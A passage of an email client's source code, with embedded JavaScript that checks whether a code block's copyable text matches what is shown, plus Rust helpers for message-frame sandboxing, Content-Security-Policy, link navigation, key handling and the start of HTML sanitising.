if(veiled(cs)||cs.backdropFilter&&cs.backdropFilter!=='none'||cs.clipPath&&cs.clipPath!=='none'||cs.clip&&cs.clip!=='auto')return 'veiled';
if(cs.transform&&cs.transform!=='none'&&!/^matrix\(1, 0, 0, 1, [-\d.]+, [-\d.]+\)$/.test(cs.transform)||cs.scale&&cs.scale!=='none'||cs.rotate&&cs.rotate!=='none'||cs.perspective&&cs.perspective!=='none'||cs.zoom&&cs.zoom!=='normal'&&parseFloat(cs.zoom)!==1)return 'transform';
if(cs.isolation&&cs.isolation!=='auto'||cs.willChange&&cs.willChange!=='auto')return 'stacking';
if(cs.zIndex!=='auto'&&parseFloat(cs.zIndex)<0)return 'stacking';
if(cs.contain&&cs.contain!=='none')return 'contain';
if(cs.outlineStyle!=='none'&&px(cs.outlineWidth)>0&&px(cs.outlineOffset)<0)return 'outline';
if(/inset/.test(cs.boxShadow||''))return 'shadow';
if(/text/.test(cs.backgroundClip||'')||/text/.test(cs.webkitBackgroundClip||''))return 'background';
if(!/^(none|underline)$/.test(cs.textDecorationLine||'none'))return 'decoration';
if(!/^(auto|default|text|pointer)$/.test(cs.cursor))return 'cursor';
if(!pseudoOk(e,true))return 'content';return ''}
// a page element reaching over the pre: it may paint nothing at all
function overOk(e){var cs=gCS(e),tn=String(gTN.call(e)).toUpperCase();
if(REPLACED.test(tn)&&tn!=='PRE'&&tn!=='CODE')return 'replaced';if(ownText(e))return 'text';
if(alpha(cs.backgroundColor)>0||cs.backgroundImage&&cs.backgroundImage!=='none')return 'background';
if(['Top','Right','Bottom','Left'].some(function(s){return px(cs['border'+s+'Width'])>0&&!/^(none|hidden)$/.test(cs['border'+s+'Style'])}))return 'border';
if(cs.outlineStyle!=='none'&&px(cs.outlineWidth)>0||cs.boxShadow&&cs.boxShadow!=='none'||cs.textShadow&&cs.textShadow!=='none')return 'shadow';
if(veiled(cs)||cs.backdropFilter&&cs.backdropFilter!=='none')return 'veiled';
if(cs.content&&cs.content!=='normal'&&cs.content!=='none'||!pseudoOk(e,false))return 'content';
if(cs.zIndex!=='auto')return 'stacking';if(!/^(auto|default|text|pointer)$/.test(cs.cursor))return 'cursor';return ''}
var REPLACED=/^(IMG|IMAGE|INPUT|TEXTAREA|SELECT|OPTION|BUTTON|CANVAS|SVG|MATH|OBJECT|EMBED|VIDEO|AUDIO|IFRAME|FRAME|PICTURE|METER|PROGRESS|MARQUEE|NOSCRIPT|TEMPLATE|SLOT|PRE|CODE)$/;
function pseudoOk(e,loose){for(var q=0;q<3;q++){var ps=gCS(e,['::before','::after','::marker'][q]),c=ps.content;if(!c||c==='none'||c==='normal')continue;
if(q===2&&!/list-item/.test(gCS(e).display))continue;
// an ancestor's empty, in-flow pseudo-box (a clearfix) paints nothing over the block
if(loose&&(c==='""'||c==="''")&&ps.position==='static'&&alpha(ps.backgroundColor)<0.01&&(!ps.backgroundImage||ps.backgroundImage==='none')&&px(ps.borderTopWidth)+px(ps.borderBottomWidth)+px(ps.borderLeftWidth)+px(ps.borderRightWidth)===0)continue;
return false}return true}
function tricky(pre,code,d){try{
var R=pageRules(d);if(!R)return 'sheets';
for(var i=0;i<R.sel.length;i++){var sl=R.sel[i][0];if(/::?first-(line|letter)/i.test(sl))return 'first-line';if(/::(selection|target-text|spelling-error|grammar-error|highlight\()/i.test(sl))return 'highlight';
// pseudo-elements: only ::before, ::after and ::marker (checked below) are let through; any other
// (scroll buttons and markers, columns, details content, scrollbars, parts, placeholders) refuses
var pm,pre_=/::([\w-]+)/g;while((pm=pre_.exec(sl)))if(!/^(before|after|marker)$/i.test(pm[1]))return 'pseudo:'+pm[1].toLowerCase();
if(DYN.test(sl)&&!dynSafe(R.sel[i][1]))return 'hover'}
var outside=false;(function walkOut(el){for(var n=gFC.call(el);n&&!outside;n=gNS.call(n)){if(n===code)continue;var t=gNT.call(n);if(t===3){if(/\S/.test(gNV.call(n)))outside=true}else if(t===1)walkOut(n)}})(pre);
if(outside)return 'outside';
// a soft hyphen shows a hyphen that is not copied (or hides where a word breaks)
var shy=false;(function walkShy(el){for(var n=gFC.call(el);n&&!shy;n=gNS.call(n)){var t=gNT.call(n);if(t===3){if(gNV.call(n).indexOf('\u00ad')>=0)shy=true}else if(t===1)walkShy(n)}})(code);
if(shy)return 'soft-hyphen';
var all=qsaE.call(pre,'*');if(all.length>=CODE_ELS)return 'size';
var chain=[];for(var c=code;c&&c!==pre;c=gPE.call(c))chain.push(c);
var block=[pre],ups=[],overs=[];for(var a=0;a<all.length;a++)block.push(all[a]);
for(var b0=0;b0<block.length;b0++){var e0=block[b0],t0=String(gTN.call(e0)).toUpperCase();
if(e0===pre||e0===code)continue;if(chain.indexOf(e0)>=0?t0!=='SPAN':!(nCont.call(code,e0)&&INTAGS.test(t0)))return 'tag:'+t0.toLowerCase()}
for(var u=gPE.call(pre);u&&gNT.call(u)===1;u=gPE.call(u))ups.push(u);
for(var ce=0;ce<block.length;ce++)if(gIsCE.call(block[ce]))return 'editable';
var p0=gBCR.call(pre),pcs=gCS(pre),page=qsa.call(d,'*');if(page.length>PAGE_ELS)return 'size';
// where the pre's text can be: its box, and with overflow visible all it spills over
var p=pcs.overflowX==='visible'||pcs.overflowY==='visible'?{left:p0.left,top:p0.top,right:Math.max(p0.right,p0.left+gSW.call(pre)),bottom:Math.max(p0.bottom,p0.top+gSH.call(pre))}:p0;
for(var g=0;g<page.length;g++){var e=page[g];var cs=gCS(e);
// a reflection is drawn wherever its offset says: anywhere on the page refuses
if(cs.webkitBoxReflect&&cs.webkitBoxReflect!=='none')return 'over:reflect';
if(nCont.call(e,pre)||nCont.call(pre,e))continue;if(cs.display==='none')continue;
var r=gBCR.call(e),o=overhang(cs),loose=false;
for(var q=0;q<2;q++){var ps=gCS(e,q?'::after':'::before');if(movedPseudo(ps))loose=true}
// its own text (and its children's) spilling out of its box when it does not clip it
var rr=r.right,rb=r.bottom;if(cs.overflowX==='visible')rr=Math.max(rr,r.left+gSW.call(e));if(cs.overflowY==='visible')rb=Math.max(rb,r.top+gSH.call(e));
if(loose||rr+o>p.left&&r.left-o<p.right&&rb+o>p.top&&r.top-o<p.bottom)overs.push(e)}
var fams={};R.fonts.forEach(function(f){famList(f).forEach(function(x){fams[x]=1})});
ffEach.call(gFonts.call(d),function(f){famList(f.family).forEach(function(x){fams[x]=1})});
var dyn=[];for(var i2=0;i2<R.sel.length;i2++){var s=R.sel[i2][0];if(DYN.test(s)){var st=s.replace(new RegExp(DYN.source,'gi'),'').trim();dyn.push(st===''?'*':st)}}
var every=block.concat(ups,overs);
for(var k2=0;k2<every.length;k2++)for(var j=0;j<dyn.length;j++){var hit;try{hit=mtch.call(every[k2],dyn[j])}catch(x){return 'hover'}if(hit)return 'hover'}
// every computed property of the block against the reference of its tag
var REF=refStyles(d),ctx={fams:fams},size=px(gCS(code).fontSize),ccs=gCS(code),cbg=under(code),cfg=rgb3(ccs.webkitTextFillColor||ccs.color);
if(!cbg||!cfg)return 'style:background';var need=3;
for(var b=0;b<block.length;b++){var el=block[b],tn=String(gTN.call(el)).toUpperCase();if(tn==='BR'||tn==='WBR')continue;
var role=el===pre?'pre':(el===code||chain.indexOf(el)>=0)?'chain':'in',ref=REF[tn]||REF.SPAN,cs2=gCS(el);
// its ::before / ::after / ::marker: none (generated text is not the code's)
if(!pseudoOk(el,false))return 'diff:content';
for(var pi=0;pi<cs2.length;pi++){var pn=cs2[pi];if(pn.slice(0,2)==='--')continue;var v=cs2.getPropertyValue(pn);if(v===ref[pn])continue;if(!refOk(pn,v,ref[pn],cs2,role,ctx))return 'diff:'+pn+'='+String(v).slice(0,60)}
if(role!=='pre'&&Math.abs(px(cs2.fontSize)-size)>0.5)return 'diff:font-size';
if(role!=='pre'){var fg=rgb3(cs2.webkitTextFillColor||cs2.color),bg=under(el);if(alpha(cs2.color)<0.99)return 'diff:color';if(!bg||!fg)return 'style:background';if(contrast(fg,bg)<need)return 'contrast'}}
for(var v2=0;v2<overs.length;v2++){var w2=overOk(overs[v2]);if(w2)return 'over:'+w2+':'+String(gTN.call(overs[v2])).toLowerCase()}
var op=1;for(var z=0;z<ups.length;z++){op*=parseFloat(gCS(ups[z]).opacity);var w3=upOk(ups[z]);if(w3)return 'up:'+w3}if(op<0.99)return 'up:opacity';
return ''}catch(x){return 'error'}}
// an element whose ::before / ::after paints (a background, a border or text): a hit on the element
// may be on that box
function pseudoPaints(e){for(var q=0;q<2;q++){var ps=gCS(e,q?'::after':'::before'),c=ps.content;if(!c||c==='none'||c==='normal')continue;
if(alpha(ps.backgroundColor)>0||ps.backgroundImage&&ps.backgroundImage!=='none'||c!=='""'&&c!=="''"||px(ps.borderTopWidth)+px(ps.borderRightWidth)+px(ps.borderBottomWidth)+px(ps.borderLeftWidth)>0)return true}return false}
// an element that hides what is under it: shown, not faded out, with a solid background or a
// picture (a transparent box over text hides nothing)
function paints(e){var cs=gCS(e);if(cs.display==='none'||cs.visibility!=='visible')return false;var op=1;for(var a=e;a&&gNT.call(a)===1;a=gPE.call(a)){op*=parseFloat(gCS(a).opacity);if(op<0.5)return false}
var tn=String(gTN.call(e)).toUpperCase();return alpha(cs.backgroundColor)>=0.5||!!cs.backgroundImage&&cs.backgroundImage!=='none'||/^(IMG|SVG|VIDEO|CANVAS|IFRAME|OBJECT|EMBED)$/.test(tn)}
// boxes that paint over the page without taking the pointer (pointer-events:none, positioned):
// the hit test below does not find them. null: the page is too big to look through (refused).
function ghosts(d,code){var v=[],all=qsa.call(d,'*');if(all.length>PAGE_ELS)return null;for(var i=0;i<all.length;i++){var e=all[i];if(nCont.call(e,code))continue;var cs=gCS(e);
if(cs.pointerEvents!=='none'||cs.position==='static'||!paints(e))continue;var r=gBCR.call(e);if(r.width>0&&r.height>0)v.push([e,r])}return v}
// whether the point (x, y) of text node `n` (in `par`) is under something else that paints: the
// first box at the point that holds the text and is inside the pre is its own; anything above it
// that paints covers it (a child of the same parent too, static or not, and an ancestor of the pre
// drawn on top of it: a pre stacked behind its ancestor's background)
function hidden(n,par,x,y,d,gh,pre){var st=efps.call(d,x,y);for(var k=0;k<st.length;k++){var h=st[k];if(nCont.call(h,n)&&(h===pre||nCont.call(pre,h)))break;if(paints(h)||pseudoPaints(h))return true}
for(var j=0;j<gh.length;j++){var q=gh[j][1];if(!nCont.call(gh[j][0],n)&&x>=q.left&&x<q.right&&y>=q.top&&y<q.bottom)return true}return false}
// where text node `n` (in `par`) is, tried character by character (each glyph's own box): 0 on
// screen, 1 reachable but scrolled off screen, 2 out of reach or any character covered by another
// element (left out), 3 cut by its box (part of it shows, part can never), 4 too much to try
// (`budget` of characters spent: refused)
function place(n,par,box,scr,d,gh,budget,pre,vis){var v=gNV.call(n),rg=mkR.call(d),off=false,inside=0,away=0,firstAway=-1;placeCut=0;
for(var i=0;i<v.length;i++){var c=v.charCodeAt(i);if(c>=0xDC00&&c<=0xDFFF||/\s/.test(v.charAt(i)))continue;
if(--budget.n<0)return 4;var j=i+1;if(c>=0xD800&&c<=0xDBFF&&j<v.length)j++;
rStart.call(rg,n,i);rEnd.call(rg,n,j);var rs=rRects.call(rg),seen=false;
for(var q=0;q<rs.length;q++){var r=rs[q];if(r.width<=0||r.height<=0)continue;seen=true;
if(r.right<=box[0]||r.left>=box[2]||r.bottom<=box[1]||r.top>=box[3]){away++;if(firstAway<0)firstAway=i;continue}
if(r.left<box[0]-1||r.right>box[2]+1||r.top<box[1]-1||r.bottom>box[3]+1){placeCut=i;return 3}
inside++;var x=(r.left+r.right)/2,y=(r.top+r.bottom)/2;
// scrolled out of view inside the pre itself: what can't be seen there can't be checked
if(vis&&(x<vis[0]||x>=vis[2]||y<vis[1]||y>=vis[3])){placeCut=i;return 5}
if(x<scr[0]||x>=scr[2]||y<scr[1]||y>=scr[3]){off=true;continue}
if(hidden(n,par,x,y,d,gh,pre))return 2}}
if(away&&inside){placeCut=firstAway;return 3}if(away||!inside)return 2;return off?1:0}
// the text of `code` that shows inside its block (`pre`, what of it can be reached): no hidden,
// faint, background-coloured, covered, faded (the product of the opacities on the way) or
// moved-away runs. `codeOff`: how much of it is scrolled off screen now; `codeWhy`: why nothing is
// copied ("cut": text its box cuts off, so only a part of it can ever be seen; "layout": the block
// is laid out or styled so what shows may not be its text, `tricky`; "size": too big to check)
function seenText(pre,code){codeOff=0;codeWhy='';codeTrick='';codeCut=0;try{var d=gOD.call(pre),box=reach(pre),out=[],len=0;
if(!blockShows(pre))return '';codeTrick=tricky(pre,code,d);if(codeTrick==='size'){codeWhy='size';return ''}if(codeTrick){codeWhy='layout';return ''}
var op=1;for(var e=code;e&&e!==pre;e=gPE.call(e)){if(unseen(e,box))return '';op*=parseFloat(gCS(e).opacity)}if(op<0.5)return '';
var gh=ghosts(d,code);if(!gh){codeWhy='size';return ''}
var p=gBCR.call(pre),fr=cur?gBCR.call(cur):{left:0,top:0},w=gView.call(d),budget={n:CODE_PTS},pcs2=gCS(pre),
// a scrolling pre: what shows of it is its client area
vis=/auto|scroll/.test(pcs2.overflowX+' '+pcs2.overflowY)?[p.left+px(pcs2.borderLeftWidth),p.top+px(pcs2.borderTopWidth),p.left+px(pcs2.borderLeftWidth)+gCW.call(pre),p.top+px(pcs2.borderTopWidth)+gCH.call(pre)]:null,
scr=[Math.max(0,-fr.left,p.left),Math.max(0,-fr.top,p.top),Math.min(w.innerWidth,innerWidth-fr.left,p.right),Math.min(w.innerHeight,innerHeight-fr.top,p.bottom)];
(function walk(el,o){for(var n=gFC.call(el);n&&len<=CODE_MAX&&codeWhy!=='size'&&codeWhy!=='scrolled';n=gNS.call(n)){var t=gNT.call(n);if(t===3){var v=gNV.call(n);
if(/\S/.test(v)){var at=place(n,el,box,scr,d,gh,budget,pre,vis);if(at===4){codeWhy='size';return}if(at===5){if(!codeCut)codeCut=(out.join('')+v.slice(0,placeCut)).split('\n').length;codeWhy='scrolled';return}if(at===2)continue;if(at===3){if(!codeCut)codeCut=(out.join('')+v.slice(0,placeCut)).split('\n').length;codeWhy='cut';continue}if(at===1)codeOff+=v.length}out.push(v);len+=v.length}
else if(t===1){var tn=gTN.call(n);if(tn==='BR'){out.push('\n');len++;continue}if(tn==='STYLE'||tn==='SCRIPT'||tn==='TEMPLATE'||tn==='NOSCRIPT')continue;
var o2=o*parseFloat(gCS(n).opacity);if(o2>=0.5&&!unseen(n,box))walk(n,o2)}}})(code,op);
if(codeWhy)return '';
if(out.join('').indexOf('\u00ad')>=0){codeWhy='layout';codeTrick='soft-hyphen';return ''}
return len>CODE_MAX?'':out.join('')}catch(e){return ''}}
function codeClear(){if(cbox){cbox.remove();cbox=null}}
function codeStyle(dark){return 'all:initial;position:fixed;display:block;box-sizing:border-box;height:20px;padding:0 6px;margin:0;border-radius:4px;font:11px/18px system-ui,sans-serif;cursor:pointer;white-space:nowrap;opacity:1;visibility:visible;pointer-events:auto;'+
(dark?'background:#2b2522;color:#f3ece6;border:1px solid rgba(255,255,255,.28)':'background:#ffffff;color:#20160d;border:1px solid rgba(0,0,0,.22)')}
function darkBg(bg){var m=/^#([0-9a-f]{2})([0-9a-f]{2})([0-9a-f]{2})/i.exec(bg||'');if(!m)return false;return (parseInt(m[1],16)*299+parseInt(m[2],16)*587+parseInt(m[3],16)*114)/1000<128}
function codeBuild(){codeClear();var f=cur,d=null;if(!f)return;try{d=f.contentDocument}catch(e){}if(!d)return;codeSheet(d);
var pres=qsa.call(d,'pre'),list=[];for(var i=0;i<pres.length&&list.length<80;i++){var c=qs1.call(pres[i],'code');if(c)list.push([pres[i],c])}
if(!list.length)return;var st=codeStyle(darkBg(f._bg));
cbox=document.createElement('div');cbox.style.cssText='all:initial;position:fixed;left:0;top:0;width:0;height:0;overflow:visible;z-index:2147483647';
// the wheel over a button scrolls the message under it (in a conversation the reader takes it: wh)
cbox.addEventListener('wheel',function(e){if(conv)return;e.preventDefault();try{f.contentWindow.scrollBy(e.deltaX,e.deltaY)}catch(x){}},{passive:false});
for(var j=0;j<list.length;j++)(function(pre,code){var b=document.createElement('button');b.type='button';b.textContent='Copy code';b.style.cssText=st;b._pre=pre;b._code=code;b._f=f;
b.addEventListener('click',function(e){e.preventDefault();e.stopPropagation();if(!e.isTrusted||cur!==f||!cbox||b.parentNode!==cbox||!codeOk(b))return;
var t=seenText(pre,code);if(codeWhy)post('code:'+JSON.stringify([f._s,'',0,codeWhy,codeCut]));else if(t&&t.length<=CODE_MAX)post('code:'+JSON.stringify([f._s,t,codeOff]))});cbox.appendChild(b)})(list[j][0],list[j][1]);
document.body.appendChild(cbox);codePlace()}
// each button at the top right of its block while the block is on screen and wide enough (on a
// block shorter than the button, it hangs from the block's top edge)
function codePlace(){if(!cbox)return;var vw=window.innerWidth,vh=window.innerHeight,bs=cbox.children;
for(var i=0;i<bs.length;i++){var b=bs[i],pre=b._pre,r=null;try{if(b._f===cur&&blockShows(pre))r=gBCR.call(pre)}catch(e){}
if(!r||r.bottom<=0||r.top>=vh||r.right<=0||r.left>=vw){b.style.display='none';continue}
b.style.display='block';var w=b.offsetWidth,h=b.offsetHeight;if(r.width<w+8||r.height<8){b.style.display='none';continue}
var y=r.height>=h+6?Math.max(Math.min(Math.max(r.top,0)+3,r.bottom-h-3),r.top+3):r.top+Math.min(2,(r.height-1)/2);
b.style.left=Math.round(Math.min(r.right,vw)-w-4)+'px';b.style.top=Math.round(y)+'px'}}
// at the click: the button is as the shell drew it, a small box at the top right of its block
// (inside it, or hanging from its top edge when the block is shorter than the button)
function codeOk(b){try{codePlace();var cs=gCS(b),pcs=gCS(cbox);if(cs.display==='none'||cs.visibility!=='visible'||cs.opacity!=='1'||pcs.opacity!=='1'||pcs.visibility!=='visible'||cs.position!=='fixed')return false;
var r=b.getBoundingClientRect(),p=gBCR.call(b._pre);if(r.width<20||r.width>140||r.height<14||r.height>26)return false;
return r.left>=p.left&&r.right<=p.right&&r.top>=p.top&&r.top<p.bottom&&(r.bottom<=p.bottom||p.height<r.height+6)&&blockShows(b._pre)}catch(e){return false}}
addEventListener('resize',function(){if(cbox)requestAnimationFrame(codePlace)});
// a conversation's page has no vertical scrollbar of its own (the reader scrolls it) and stands where at() put it
function ov(f){try{var e=gDE.call(f.contentDocument);if(conv){e.style.setProperty('overflow-y','hidden','important');f.contentWindow.scrollTo(0,atY)}else e.style.removeProperty('overflow-y')}catch(x){}}
window.__bb={
 show:function(s,html,bg,sb,terms){seq=s;if(nxt){nxt.remove();nxt=null}
var f=document.createElement('iframe');if(sb!==null)f.setAttribute('sandbox',sb);f.setAttribute('title','Message');
f.style.cssText='position:absolute;left:0;top:0;width:100%;height:100%;border:0;margin:0;visibility:hidden;background:'+bg;
 f._bg=bg;f._s=s;f._terms=terms||[];nxt=f;var done=false,t0=0;
function ready(){if(done||seq!==s)return;done=true;post('ready:'+s)}
 addL.call(f,'load',function(){try{fix(f.contentDocument,f)}catch(e){}ready()});f.srcdoc=html;document.body.appendChild(f);
(function poll(){if(done||seq!==s)return;var d=null;try{d=f.contentDocument}catch(e){}
 if(d&&laidOut(d)){fix(d,f);if(!t0)t0=Date.now();if(imgsDone(d)||Date.now()-t0>350){requestAnimationFrame(ready);return}}
requestAnimationFrame(poll)})();},
reveal:function(s,fade){if(s!==seq||!nxt)return;var f=nxt;nxt=null;document.documentElement.style.background=f._bg;
if(f._keep&&cur){try{sST.call(gDE.call(f.contentDocument),gST.call(gDE.call(cur.contentDocument)))}catch(e){}}
var old=cur;cur=f;ov(f);codeBuild();
if(fade){f.style.opacity='0';f.style.transition='opacity 120ms cubic-bezier(0,0,0,1)';f.style.visibility='visible';
var mine=old?[old]:[];if(old)going.push(old);requestAnimationFrame(function(){requestAnimationFrame(function(){f.style.opacity='1'})});
// each reveal removes only the frame it faded over: a quicker next reveal still has its own
// (now fading) frame underneath until its own fade is done, so nothing flashes
setTimeout(function(){for(var i=0;i<mine.length;i++){var g=mine[i],k=going.indexOf(g);if(k>=0)going.splice(k,1);if(g!==cur&&g!==nxt)g.remove()}},180)}
else{f.style.visibility='visible';if(old)old.remove()}
watch(f,s);requestAnimationFrame(function(){post('revealed:'+s)})},
conv:function(on){conv=!!on;if(!conv)atY=0;if(cur)ov(cur)},
at:function(y){atY=y;if(!cur||!conv)return;try{cur.contentWindow.scrollTo(0,y)}catch(e){}if(cbox)codePlace()},
keep:function(){if(nxt)nxt._keep=1},
// the frame on screen (its show number is `_s`): the body menu's script reads it
cur:function(){return cur},
cancel:function(s){seq=s;if(nxt){nxt.remove();nxt=null}},
dim:function(on){if(cur)cur.style.opacity=on?'0.4':'';if(cbox)cbox.style.visibility=on?'hidden':''},
// tests and probes: where each Copy code button is and what it would copy (nothing is posted)
codes:function(){var v=[];if(!cbox)return v;codePlace();for(var i=0;i<cbox.children.length;i++){var b=cbox.children[i],r=b.getBoundingClientRect();
v.push({shown:gCS(b).display!=='none',ok:gCS(b).display!=='none'&&codeOk(b),x:r.left,y:r.top,w:r.width,h:r.height,text:seenText(b._pre,b._code),off:codeOff,why:codeWhy,trick:codeTrick,cut:codeCut})}return v},
// the Files preview: Left / Right go back to the app (previous / next file), scroll keys sent from it
arrows:function(on){arrows=!!on},
scroll:function(k){if(!cur)return;try{var w=cur.contentWindow,h=Math.max(40,w.innerHeight-40);
if(k==='Home')w.scrollTo(0,0);else if(k==='End')w.scrollTo(0,1e9);else w.scrollBy(0,k==='Up'?-40:k==='Down'?40:k==='PageUp'?-h:h)}catch(e){}},
blank:function(bg){seq++;codeClear();if(nxt){nxt.remove();nxt=null}if(cur){cur.remove();cur=null}for(var i=0;i<going.length;i++)going[i].remove();going=[];document.documentElement.style.background=bg},
clear:function(bg){if(kept){kept.remove();kept=null}this.blank(bg)},
// the Files preview takes the view: the reader's page is kept aside, hidden (its scroll
// position too), and put back when the preview closes
park:function(){codeClear();if(nxt){nxt.remove();nxt=null}if(kept){kept.remove();kept=null}for(var i=0;i<going.length;i++)going[i].remove();going=[];if(cur){cur.style.visibility='hidden';kept=cur;cur=null}},
unpark:function(s,bg){seq=s;if(nxt){nxt.remove();nxt=null}if(cur){cur.remove();cur=null}
if(kept){cur=kept;kept=null;cur.style.visibility='visible';bg=cur._bg}document.documentElement.style.background=bg;codeBuild();
requestAnimationFrame(function(){post('revealed:'+s)})}
};post('shell')})();"#;

/// The light page colour (tokens.css --page, light): under a mail shown light.
pub const LIGHT_PAGE: &str = "#fbfbfb";

thread_local! { static LIGHT_PAGE_NOW: std::cell::RefCell<String> = std::cell::RefCell::new(LIGHT_PAGE.into()); }

thread_local! { static CONV_BG: std::cell::RefCell<Option<String>> = const { std::cell::RefCell::new(None) }; }

/// In a conversation (v29-thread) a message's page sits in a card: a page that takes the reader's
/// colour takes the card's fill instead (`Some`), so no darker box shows inside the card. True
/// when it changed.
pub fn set_conv_bg(hex: Option<String>) -> bool { CONV_BG.with(|c| { let ch = *c.borrow() != hex; if ch { *c.borrow_mut() = hex; } ch }) }

fn conv_bg() -> Option<String> { CONV_BG.with(|c| c.borrow().clone()) }

/// The page colour of the light theme in use (Light, Warm and Cool differ); true when it changed.
pub fn set_light_page(hex: &str) -> bool { LIGHT_PAGE_NOW.with(|p| { let ch = *p.borrow() != hex; if ch { *p.borrow_mut() = hex.to_string(); } ch }) }

/// The light page colour now: under a mail shown light.
pub fn light_page() -> String {
    // (a light mail in the dark app keeps the light page: the card's fill is dark then)
    if !crate::DARK.with(|d| d.get()) { if let Some(c) = conv_bg() { return c; } }
    LIGHT_PAGE_NOW.with(|p| p.borrow().clone())
}

/// The reader's background in the current theme: the page colour (`pal.page`, tokens.css --page),
/// so a mail's body sits on the same colour as the reader's header around it.
pub fn reader_bg() -> String {
    if crate::DARK.with(|d| d.get()) { conv_bg().unwrap_or_else(|| "#202020".into()) } else { light_page() }
}

/// Chromium (WebView2) resolves the host names of a page's links ahead of a click unless the page
/// turns it off; the shell and every message or file page do (main.rs csp_with).
pub const NO_DNS_PREFETCH: &str = "<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">";

pub fn shell_html() -> String {
    // the shell's own policy is the most a message may get; each message frame narrows it with
    // its own (images blocked unless allowed, only our accessibility script by its hash)
    let bg = reader_bg();
    format!(
        "<!doctype html><html style=\"background:{bg}\"><head><meta charset=utf-8>{NO_DNS_PREFETCH}\
<meta http-equiv=\"Content-Security-Policy\" content=\"default-src 'none'; style-src 'unsafe-inline' *; font-src * data:; img-src * data:; script-src 'unsafe-inline'; base-uri 'none'; frame-src 'self' about:; object-src 'none'; form-action 'none'\">\
<style>html,body{{margin:0;padding:0;height:100%;overflow:hidden}}</style></head><body><script>{SHELL_JS}</script><script>{}</script></body></html>",
        crate::ui::body_menu::JS
    )
}

/// The frame's sandbox: same origin (so the shell can tell when it is laid out), popups for
/// links (they open in the browser); scripts only for our own script. No modals: nothing in a
/// message may open a dialog (alert, confirm, print).
///
/// Decision (P0, C# D-071 asks for no `allow-scripts` ever): kept as is. A frame gets
/// `allow-scripts` only when our dark-mode or accessibility script runs in it, and then the
/// frame's CSP admits exactly that script by its sha256 (`script-src 'sha256-..'`), so a
/// message's own scripts, inline handlers and `javascript:` links still do not run. The C#
/// alternative (the shell runs the effect against the frame's document) was not taken because
/// it cannot be done safely without a real window to check it in:
///   * the shell's CSP forbids eval, so the script would have to be sent as a function literal
///     in `evaluate_script` and called with the frame's document, and the accessibility script
///     (src/a11y.rs `mail_script`, which this change may not touch) calls the bare global
///     `addEventListener('DOMContentLoaded', ..)`, so it needs a shim;
///   * the timing changes (a frame's own script runs at DOMContentLoaded after its blocking
///     stylesheets; the shell would poll), which can flash light mail or compute colours before
///     remote CSS applied, and the dark pass is the one thing that must not misfire;
///   * it moves message-DOM walking into the shell's privileged realm (it holds `window.ipc`).
/// What makes the current setup safe: the CSP hash (mail cannot add a script, and a mail
/// `<meta http-equiv=CSP>` can only narrow it), `sanitize_mail_html` (no `<base>`, no meta
/// refresh, no shadowing names, so even our script's `document.X` reads are the real ones),
/// and `base-uri 'none'`. Revisit when the shell-side variant can be tried in a live window.
fn sandbox(script: bool) -> &'static str {
    if script {
        "allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-scripts"
    } else {
        "allow-same-origin allow-popups allow-popups-to-escape-sandbox"
    }
}

/// The open message was reported as phishing: no link in it leads anywhere (set when it renders).
static LINKS_OFF: AtomicBool = AtomicBool::new(false);

/// Tests that read the switch take this (it is process-wide).
#[cfg(test)]
pub static LINKS_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

/// A message reported as phishing is about to render (or not): its links are off from now on.
pub fn set_links_off(on: bool) { LINKS_OFF.store(on, Ordering::Relaxed); }

/// Whether the message on screen has its links turned off.
pub fn links_off() -> bool { LINKS_OFF.load(Ordering::Relaxed) }

#[derive(Debug, PartialEq)]
pub(crate) enum Nav { Allow, Browser, Cancel }

/// What to do with a top-level navigation of the mail view.
pub(crate) fn nav_decision(url: &str, locked: bool) -> Nav {
    let u = url.trim();
    let l = u.to_ascii_lowercase();
    // web links go to the browser (and the view stays), mailto: and files never load here
    if l.starts_with("http://") || l.starts_with("https://") { return Nav::Browser; }
    if crate::mailto::parse(u).is_some() || l.starts_with("file:") { return Nav::Cancel; }
    if !locked { return if l.starts_with("http") { Nav::Browser } else { Nav::Allow }; }
    // the message frames (srcdoc) and blank frames; the shell's own data: page loaded before
    // the lock, so after it nothing else may load here
    if l == "about:srcdoc" || l == "about:blank" { Nav::Allow } else { Nav::Cancel }
}

fn file_sandbox() -> &'static str { sandbox(false) }

/// A message frame's sandbox (the reader's WebView, src/ui/webview.rs).
pub(crate) fn mail_sandbox(script: bool) -> &'static str { sandbox(script) }

/// A key the email view caught and posts (`flags|key`), to replay in the native window so the
/// app's shortcuts work with the view focused: the modifiers (c, s, a) and the key. Anything
/// else the page sends is dropped (None).
pub fn parse_key(spec: &str) -> Option<(Vec<crate::ui_types::input::Modifier>, crate::ui_types::input::Key)> {
    use crate::ui_types::input::{Key, Modifier};
    let (flags, key) = spec.split_once('|')?;
    let key = match key {
        "Escape" => Key::Escape,
        "Delete" => Key::Delete,
        "F5" => Key::F5,
        "F9" => Key::F9,
        // only sent while the Files preview shows a file (previous / next file)
        "ArrowLeft" => Key::LeftArrow,
        "ArrowRight" => Key::RightArrow,
        k if k.chars().count() == 1 => Key::Text(k.to_string()),
        _ => return None,
    };
    let mut mods = vec![];
    if flags.contains('c') { mods.push(Modifier::Control); }
    if flags.contains('s') { mods.push(Modifier::Shift); }
    if flags.contains('a') { mods.push(Modifier::Alt); }
    Some((mods, key))
}

// ---- message HTML sanitising (the parts the frame's CSP and sandbox cannot do) ----

/// Tags `document` exposes by name (HTML "named access on Document"): a message with
/// `<img name="URL">` makes `document.URL` that element, `name="body"` makes `document.body`
/// it, `name="querySelectorAll"` replaces the method, and so on, for every member of
/// Document.prototype / Node / EventTarget (the shell and the dark script use URL, body,
/// documentElement, defaultView, readyState, head, createElement, querySelectorAll,
/// addEventListener, getComputedStyle). Rather than chase a list of names (a value can be
/// written with character references), `name` goes from all of these, and `id` from the ones
/// that are exposed by id as well (`object`). An `img` is exposed by id only together with a
/// name, which is gone, so ordinary `id`s on images (CSS hooks in newsletters) survive.
/// `image` is here too: the HTML parser rewrites that tag to `img`, so the literal `<image>`
/// must lose its `name` as well. A `<form>` does not appear here: its start tag is removed.
const NAMED_ACCESS_TAGS: &[&str] = &["img", "image", "embed", "object", "iframe", "applet", "frame"];
const NAMED_ACCESS_ID_TAGS: &[&str] = &["object", "applet"];

fn is_html_ws(b: u8) -> bool { matches!(b, b' ' | b'\t' | b'\n' | b'\r' | 0x0c) }

/// Remove from a message's HTML what would let it escape its frame's rules:
///  * `<base>` (it would move every relative URL; the frame's CSP also says `base-uri 'none'`),
